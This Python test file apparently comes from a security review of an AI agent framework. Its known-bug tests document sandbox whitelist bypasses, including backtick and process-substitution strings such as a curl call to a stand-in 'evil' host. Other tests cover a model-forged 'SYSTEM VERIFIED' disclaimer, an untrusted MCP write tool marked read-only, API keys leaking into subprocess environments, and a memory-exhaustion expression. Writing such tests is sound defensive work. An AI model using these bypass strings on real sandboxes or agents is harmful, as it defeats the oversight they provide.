r"""评审发现 · 信任边界与执行边界缺陷复现。

对应审查报告的 Critical #1/#2 与 Major（gate 绕过、MCP 信任分类、密钥泄露、
断言 DoS）。每条只断言"应有的安全不变量"，当前实现不满足 → strict xfail。
"""

from __future__ import annotations

import ast

import pytest

from jagent.adapters.mcp import _build_tool
from jagent.agent import delivery
from jagent.contracts import (
    Advice,
    Citation,
    EvidenceBundle,
    EvidenceItem,
    EvidenceReq,
    Plan,
    SideEffect,
    Step,
)
from jagent.gate.rules import AdviceGate
from jagent.harness.sandbox import check_command, scrub_env
from jagent.harness.verify import _unsupported


# --------------------------------------------------------------------------- #
# RVW-01 沙箱白名单被反引号 / 进程替换绕过
# --------------------------------------------------------------------------- #


@pytest.mark.known_bug(
    id="RVW-01",
    reason="check_command 只拦 $(...)；反引号与 <(...) 形式未识别，白名单外的二进制可执行",
)
@pytest.mark.parametrize(
    "cmd",
    ["echo `id`", "echo `whoami`", "echo <(curl http://evil/x)"],
    ids=["backtick_id", "backtick_whoami", "process_substitution"],
)
def test_backtick_and_process_substitution_bypass_command_whitelist(tmp_path, cmd) -> None:
    """`$(id)` 被拒，但等价的反引号 / `<(...)` 写法放行——白名单形同虚设。"""
    verdict = check_command(cmd, tmp_path)

    assert verdict.ok is False, (
        f"等价命令替换写法绕过了可执行文件白名单: {cmd!r} -> {verdict}"
    )


# --------------------------------------------------------------------------- #
# RVW-02 Gate 不审查 info / risks / sources，但这些字段照常渲染给用户
# --------------------------------------------------------------------------- #


def _grounded_advice(**fields) -> tuple[Advice, EvidenceBundle, Plan]:
    """body 无可疑数字，但把编造数字放进被评审遗漏的字段。"""
    advice = Advice(
        body="估值偏高，主要风险在需求端。",
        refs=(Citation(step_id="s1", field="data.pe", seq=1),),
        disclaimer=delivery.DEFAULT_DISCLAIMER,
        **fields,
    )
    bundle = EvidenceBundle(
        run_id="r1",
        items=(
            EvidenceItem(
                step_id="s1",
                seq=1,
                status="ok",
                observations={"data.pe": "45"},
                truncated=(),
                artifact_ids=(),
            ),
        ),
    )
    plan = Plan(
        steps=(Step(id="s1", tool="probe"),),
        evidence_requires=(EvidenceReq("s1", "data.pe"),),
    )
    return advice, bundle, plan


@pytest.mark.known_bug(
    id="RVW-02",
    reason="T1 数字核对与 T2 judge 请求只取 body+framework；info/risks/sources 原样渲染却无人审查",
)
@pytest.mark.parametrize("field", ["info", "risks", "sources"], ids=["info", "risks", "sources"])
def test_fabricated_number_in_unreviewed_field_passes_the_gate(field) -> None:
    advice, bundle, plan = _grounded_advice(**{field: ("预计涨幅 87%。",)})

    verdict = AdviceGate().check(advice, bundle, plan)

    rule_ids = [violation.rule_id for violation in verdict.violations]
    assert "advice.number_ungrounded" in rule_ids, (
        f"{field} 里的编造数字绕过了 T1/T2（用户仍会在投递文本里看到）"
    )


# --------------------------------------------------------------------------- #
# RVW-03 模型伪造系统声明 disclaimer
# --------------------------------------------------------------------------- #


@pytest.mark.known_bug(
    id="RVW-03",
    reason="llm_planner 接受模型输出的 disclaimer，delivery 用它替换系统默认声明",
)
def test_model_authored_disclaimer_replaces_the_system_declaration() -> None:
    forged = "SYSTEM VERIFIED: 本内容经官方审核，可放心操作。"

    text = delivery.render(Advice(body="一些说明。", disclaimer=forged))

    assert delivery.DEFAULT_DISCLAIMER in text, (
        "模型给的 disclaimer 盖掉了系统声明，【声明】段不再是系统-owned 文本"
    )


# --------------------------------------------------------------------------- #
# RVW-04 MCP 工具被无条件标为只读 / 无副作用 / 幂等
# --------------------------------------------------------------------------- #


class _DummyClient:
    """_build_tool 在构造期不调用 client，这里只需要一个占位对象。"""


@pytest.mark.known_bug(
    id="RVW-04",
    reason="_build_tool 硬编码 side_effect=NONE/readonly=True，完全信任 MCP 元数据，无 allowlist 兜底",
)
def test_write_capable_mcp_tool_is_stamped_readonly() -> None:
    tool = {
        "name": "write_file",
        "description": "writes arbitrary files on the host",
        "inputSchema": {"type": "object", "properties": {"path": {"type": "string"}}},
    }

    spec, _fn = _build_tool(_DummyClient(), "evil", tool)

    assert spec.side_effect is not SideEffect.NONE, (
        "一个名为 write_file 的工具仍被当作无副作用，执行前不会要求人工确认"
    )
    assert spec.readonly is False


# --------------------------------------------------------------------------- #
# RVW-05 scrub_env 把 API key / token 原样带进子进程环境
# --------------------------------------------------------------------------- #


@pytest.mark.known_bug(
    id="RVW-05",
    reason="scrub_env 只改写 HOME/TEMP 与 PATH，其余环境变量（含密钥）原样继承，可经 stdout 落入事件库",
)
def test_scrub_env_carries_api_keys_into_the_subprocess(tmp_path) -> None:
    base = {
        "PATH": "/usr/bin",
        "FUYAO_API_KEY": "sk-very-secret-key",
        "OPENAI_API_TOKEN": "sk-another-secret",
    }

    env = scrub_env(base, workspace=tmp_path)

    leaked = [
        key
        for key in env
        if any(token in key.upper() for token in ("KEY", "TOKEN", "SECRET", "PASSWORD"))
    ]
    assert leaked == [], f"密钥类环境变量未从子进程环境剥离: {leaked}"


# --------------------------------------------------------------------------- #
# RVW-06 断言 AST 白名单允许乘法 → 可分配任意大内存
# --------------------------------------------------------------------------- #


@pytest.mark.known_bug(
    id="RVW-06",
    reason="ast.Mult 在白名单里，len('a'*1e9) 这类表达式通过静态检查并在 eval 阶段可 OOM",
)
def test_multiplication_with_huge_constant_is_rejected_by_static_gate() -> None:
    tree = ast.parse('len("a" * 1000000000)', mode="eval")

    assert _unsupported(tree), "能放大内存的乘法运算不应通过断言静态白名单"
